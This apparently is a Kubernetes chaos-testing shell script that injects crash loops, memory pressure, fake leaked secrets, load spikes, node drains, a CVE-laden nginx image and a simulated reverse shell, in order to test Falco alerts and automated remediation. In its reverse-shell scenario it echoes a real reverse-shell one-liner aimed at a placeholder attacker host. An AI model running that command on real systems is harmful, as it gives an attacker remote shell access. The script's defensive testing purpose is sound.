#!/usr/bin/env bash
# =============================================================================
# Failure Simulation Scenarios
# Demonstrates platform observability, alerting, and AI-driven remediation
# by injecting controlled failures into the cluster.
#
# Usage:
#   ./scripts/simulation/simulate-failures.sh <scenario> [--namespace <ns>]
#
# Scenarios:
#   crash-loop        Pod crash loop (bad config injection)
#   memory-leak       Simulated memory pressure
#   secret-leak       Expose secret via env var misconfiguration
#   traffic-spike     Load generator targeting a service
#   latency           Inject network latency via tc
#   node-failure      Cordon + drain a node
#   vulnerable-image  Deploy image with known CVEs
#   reverse-shell     Safe reverse shell simulation (Falco trigger)
# =============================================================================
set -euo pipefail

SCENARIO="${1:-help}"
NAMESPACE="${3:-default}"
DRY_RUN="${DRY_RUN:-false}"

RED='\033[0;31m'; YELLOW='\033[1;33m'; GREEN='\033[0;32m'
CYAN='\033[0;36m'; MAGENTA='\033[0;35m'; NC='\033[0m'

alert()   { echo -e "${RED}[SIM]${NC} $*"; }
warn()    { echo -e "${YELLOW}[!]${NC} $*"; }
log()     { echo -e "${GREEN}[✓]${NC} $*"; }
info()    { echo -e "${CYAN}[i]${NC} $*"; }
section() { echo -e "\n${MAGENTA}━━━ $* ━━━${NC}"; }

print_help() {
  echo ""
  echo "  AI GitOps Platform — Failure Simulation Tool"
  echo ""
  echo "  Usage: $0 <scenario> [--namespace <namespace>]"
  echo ""
  echo "  Scenarios:"
  printf "  %-20s %s\n" "crash-loop"       "Inject bad env var to cause crash loop"
  printf "  %-20s %s\n" "memory-leak"      "Deploy memory-hungry pod to trigger OOM"
  printf "  %-20s %s\n" "secret-leak"      "Log a sensitive value to stdout"
  printf "  %-20s %s\n" "traffic-spike"    "Generate 10k RPS to a service"
  printf "  %-20s %s\n" "latency"          "Add 500ms network delay to a pod"
  printf "  %-20s %s\n" "node-failure"     "Cordon and drain a worker node"
  printf "  %-20s %s\n" "vulnerable-image" "Deploy image with HIGH/CRITICAL CVEs"
  printf "  %-20s %s\n" "reverse-shell"    "Trigger Falco reverse-shell rule (safe)"
  printf "  %-20s %s\n" "cleanup"          "Remove all simulation resources"
  echo ""
}

# ─── Scenario 1: Crash Loop ───────────────────────────────────────────────────
simulate_crash_loop() {
  section "SCENARIO: Pod Crash Loop"
  info "Symptoms: Pod restarts repeatedly, CrashLoopBackOff status"
  info "Expected alerts: PodCrashLooping → AIOps rollback"
  info "Dashboard: Grafana → Pod Restarts panel"
  echo ""

  alert "Injecting bad env var into auth-service to cause crash loop..."
  kubectl patch deployment auth-service -n auth-service \
    --type='json' \
    -p='[{"op":"add","path":"/spec/template/spec/containers/0/env/-","value":{"name":"DATABASE_URL","value":"INTENTIONALLY_INVALID_://bad-url"}}]'

  log "Patch applied — watch with: kubectl get pods -n auth-service -w"
  info ""
  info "Expected timeline:"
  info "  0s   — Pod restarts due to bad config"
  info "  30s  — CrashLoopBackOff status"
  info "  60s  — Prometheus alert: PodCrashLooping fires"
  info "  90s  — AIOps Engine detects and triggers rollback"
  info "  120s — Service restored"
  info ""
  warn "Cleanup: ./simulate-failures.sh cleanup crash-loop"
}

cleanup_crash_loop() {
  kubectl rollout undo deployment/auth-service -n auth-service
  log "auth-service rolled back"
}

# ─── Scenario 2: Memory Leak ─────────────────────────────────────────────────
simulate_memory_leak() {
  section "SCENARIO: Memory Leak Simulation"
  info "Symptoms: Steadily increasing memory, eventual OOMKill"
  info "Expected alerts: NodeHighMemoryUsage, PodOOMKilled"
  info "AI detection: Anomaly detector rate-of-change analysis"
  echo ""

  kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: memory-leak-sim
  namespace: default
  labels:
    simulation: memory-leak
    app.kubernetes.io/name: sim-memory-leak
spec:
  containers:
    - name: stress
      image: polinux/stress:latest
      command: ["stress", "--vm", "1", "--vm-bytes", "800M", "--vm-hang", "0"]
      resources:
        requests: {cpu: 100m, memory: 128Mi}
        limits:   {cpu: 200m, memory: 512Mi}   # Will OOMKill at 512Mi
  restartPolicy: Never
EOF

  log "Memory stress pod deployed"
  info "Watch: kubectl top pod memory-leak-sim -n default"
  info "Expected OOMKill in ~30s, then Prometheus alert fires"
}

cleanup_memory_leak() {
  kubectl delete pod memory-leak-sim -n default --ignore-not-found
  log "Memory leak sim cleaned up"
}

# ─── Scenario 3: Secret Leak ─────────────────────────────────────────────────
simulate_secret_leak() {
  section "SCENARIO: Secret Leak to Logs"
  info "Symptoms: Sensitive data (API keys, passwords) visible in pod logs"
  info "Expected: Gitleaks/log scanner alert, AIOps notification"
  echo ""

  kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: secret-leak-sim
  namespace: default
  labels:
    simulation: secret-leak
spec:
  containers:
    - name: logger
      image: busybox:1.36
      command:
        - sh
        - -c
        - |
          echo "Starting payment processor..."
          echo "Connecting to Stripe with key: sk_live_SIMULATION_FAKE_KEY_NOT_REAL_abc123def456"
          echo "Database password: SIMULATION_FAKE_PASSWORD_postgres123"
          echo "AWS Secret: SIMULATION_FAKE_AKID:SIMULATION_FAKE_SECRET"
          echo "NOTE: This is a SIMULATION — no real secrets are exposed"
          sleep 300
  restartPolicy: Never
EOF

  log "Secret-leak simulation pod deployed"
  info "Check logs: kubectl logs secret-leak-sim -n default"
  warn "In production: Falco + log scanner would detect and alert on these patterns"
}

cleanup_secret_leak() {
  kubectl delete pod secret-leak-sim -n default --ignore-not-found
  log "Secret leak sim cleaned up"
}

# ─── Scenario 4: Traffic Spike ────────────────────────────────────────────────
simulate_traffic_spike() {
  section "SCENARIO: Traffic Spike"
  info "Symptoms: Rapid RPS increase, latency degradation, potential 503s"
  info "Expected: HPA scales up, Prometheus alert fires"
  info "AI action: Capacity forecast triggered"
  echo ""

  # Check if hey (HTTP load generator) is available
  if ! command -v hey &>/dev/null; then
    warn "Installing 'hey' load generator..."
    curl -fsSL https://hey-release.s3.us-east-2.amazonaws.com/hey_linux_amd64 \
      -o /usr/local/bin/hey && chmod +x /usr/local/bin/hey
  fi

  TARGET_URL="${TARGET_URL:-http://localhost:8080/api/auth/health}"
  info "Sending 10,000 requests at 500 RPS to ${TARGET_URL}..."

  hey -n 10000 -c 50 -q 500 "$TARGET_URL" &
  HEY_PID=$!

  log "Load generator PID: ${HEY_PID}"
  info "Watch HPA: kubectl get hpa -A -w"
  info "Grafana: Dashboard → Request Rate panel"
  info "Stop: kill ${HEY_PID}"
}

# ─── Scenario 5: Latency Injection ────────────────────────────────────────────
simulate_latency() {
  section "SCENARIO: Network Latency Injection"
  info "Symptoms: P99 latency spike, SLO burn rate alert"
  info "Expected alert: HighLatencyP99"
  echo ""

  kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: latency-injector
  namespace: default
  labels:
    simulation: latency
spec:
  hostNetwork: false
  containers:
    - name: latency-sim
      image: busybox:1.36
      command:
        - sh
        - -c
        - |
          echo "Simulating 500ms latency — NOT using tc (requires NET_ADMIN)"
          echo "In real deployment: use Istio fault injection or tc netem"
          echo "Istio example:"
          echo "  kind: VirtualService"
          echo "  fault:"
          echo "    delay:"
          echo "      percentage: {value: 100}"
          echo "      fixedDelay: 500ms"
          sleep 300
  restartPolicy: Never
EOF

  log "Latency simulation running"
  info "For real injection, apply Istio VirtualService:"
  cat <<'ISTIO'
apiVersion: networking.istio.io/v1alpha3
kind: VirtualService
metadata:
  name: auth-service-fault
  namespace: auth-service
spec:
  hosts: [auth-service]
  http:
    - fault:
        delay:
          percentage: {value: 100.0}
          fixedDelay: 500ms
      route:
        - destination:
            host: auth-service
ISTIO
}

# ─── Scenario 6: Node Failure ─────────────────────────────────────────────────
simulate_node_failure() {
  section "SCENARIO: Node Failure Simulation"
  info "Symptoms: Pods evicted/rescheduled, NodeNotReady alert"
  info "Expected: Cluster autoscaler provisions replacement node"
  echo ""

  TARGET_NODE=$(kubectl get nodes -l role=application \
    --no-headers -o custom-columns=NAME:.metadata.name | head -1)

  if [[ -z "$TARGET_NODE" ]]; then
    warn "No application nodes found — using any worker node"
    TARGET_NODE=$(kubectl get nodes --no-headers \
      -o custom-columns=NAME:.metadata.name | tail -1)
  fi

  info "Target node: ${TARGET_NODE}"
  warn "This will cordon and drain the node — pods will reschedule"

  if [[ "$DRY_RUN" == "true" ]]; then
    warn "DRY RUN: Would run: kubectl cordon ${TARGET_NODE} && kubectl drain ..."
    return
  fi

  kubectl cordon "$TARGET_NODE"
  log "Node ${TARGET_NODE} cordoned"

  kubectl drain "$TARGET_NODE" \
    --ignore-daemonsets \
    --delete-emptydir-data \
    --grace-period=30 \
    --timeout=120s || warn "Drain had non-fatal errors"

  log "Node ${TARGET_NODE} drained"
  info "Watch pod rescheduling: kubectl get pods -A -o wide -w"
  warn "Restore: kubectl uncordon ${TARGET_NODE}"
}

# ─── Scenario 7: Vulnerable Image ────────────────────────────────────────────
simulate_vulnerable_image() {
  section "SCENARIO: Vulnerable Image Deployment"
  info "Demonstrates: Trivy scan catching CVEs, Kyverno blocking policy violation"
  echo ""

  alert "Attempting to deploy image with known HIGH/CRITICAL CVEs..."
  info "In a secured cluster, Kyverno imageVerification policy would block this."

  kubectl apply -f - <<'EOF' || warn "Deployment blocked by admission control (expected!)"
apiVersion: apps/v1
kind: Deployment
metadata:
  name: vulnerable-app-sim
  namespace: default
  labels:
    simulation: vulnerable-image
spec:
  replicas: 1
  selector:
    matchLabels:
      app: vulnerable-sim
  template:
    metadata:
      labels:
        app: vulnerable-sim
        simulation: "true"
    spec:
      containers:
        - name: vulnerable
          image: nginx:1.14.0   # Old nginx with known CVEs (SIMULATION)
          resources:
            requests: {cpu: 10m, memory: 32Mi}
            limits:   {cpu: 50m, memory: 64Mi}
EOF

  info ""
  info "Trivy scan command (run this to see CVEs):"
  info "  trivy image nginx:1.14.0 --severity HIGH,CRITICAL"
}

# ─── Scenario 8: Reverse Shell (Safe Falco Trigger) ──────────────────────────
simulate_reverse_shell() {
  section "SCENARIO: Reverse Shell Simulation (Falco Trigger)"
  info "Triggers Falco rule: 'Reverse Shell Detected'"
  info "Expected: CRITICAL Falco alert → AIOps threat analysis → Pod quarantine"
  warn "This is SAFE — the connection target is localhost, no real attack"
  echo ""

  kubectl apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: reverse-shell-sim
  namespace: default
  labels:
    simulation: reverse-shell
spec:
  containers:
    - name: attacker-sim
      image: busybox:1.36
      command:
        - sh
        - -c
        - |
          echo "Simulating reverse shell behavior for Falco detection..."
          echo "In a real attack: bash -i >& /dev/tcp/attacker.com/4444 0>&1"
          echo "Falco detects: shell process + outbound network connection"
          # Simulate the pattern without actual network connection
          nc -z 127.0.0.1 12345 2>/dev/null || true
          echo "Falco should have fired: Reverse Shell Detected rule"
          sleep 300
  restartPolicy: Never
EOF

  log "Reverse shell simulation pod deployed"
  info "Watch Falco alerts: kubectl logs -l app.kubernetes.io/name=falco -n falco -f"
  info "Check AIOps Engine: curl http://localhost:8000/api/v1/incidents/"
}

# ─── Cleanup ─────────────────────────────────────────────────────────────────
simulate_cleanup() {
  local target="${2:-all}"
  section "CLEANUP: ${target}"

  case "$target" in
    crash-loop)     cleanup_crash_loop ;;
    memory-leak)    cleanup_memory_leak ;;
    secret-leak)    cleanup_secret_leak ;;
    all|*)
      cleanup_crash_loop   2>/dev/null || true
      cleanup_memory_leak  2>/dev/null || true
      cleanup_secret_leak  2>/dev/null || true
      kubectl delete pod latency-injector    -n default --ignore-not-found
      kubectl delete pod reverse-shell-sim   -n default --ignore-not-found
      kubectl delete deployment vulnerable-app-sim -n default --ignore-not-found
      kubectl delete networkpolicy -l "simulation=reverse-shell" -n default --ignore-not-found
      log "All simulation resources cleaned up"
      ;;
  esac
}

# ─── Dispatch ─────────────────────────────────────────────────────────────────
case "$SCENARIO" in
  crash-loop)         simulate_crash_loop ;;
  memory-leak)        simulate_memory_leak ;;
  secret-leak)        simulate_secret_leak ;;
  traffic-spike)      simulate_traffic_spike ;;
  latency)            simulate_latency ;;
  node-failure)       simulate_node_failure ;;
  vulnerable-image)   simulate_vulnerable_image ;;
  reverse-shell)      simulate_reverse_shell ;;
  cleanup)            simulate_cleanup "$@" ;;
  help|--help|-h|*)   print_help ;;
esac
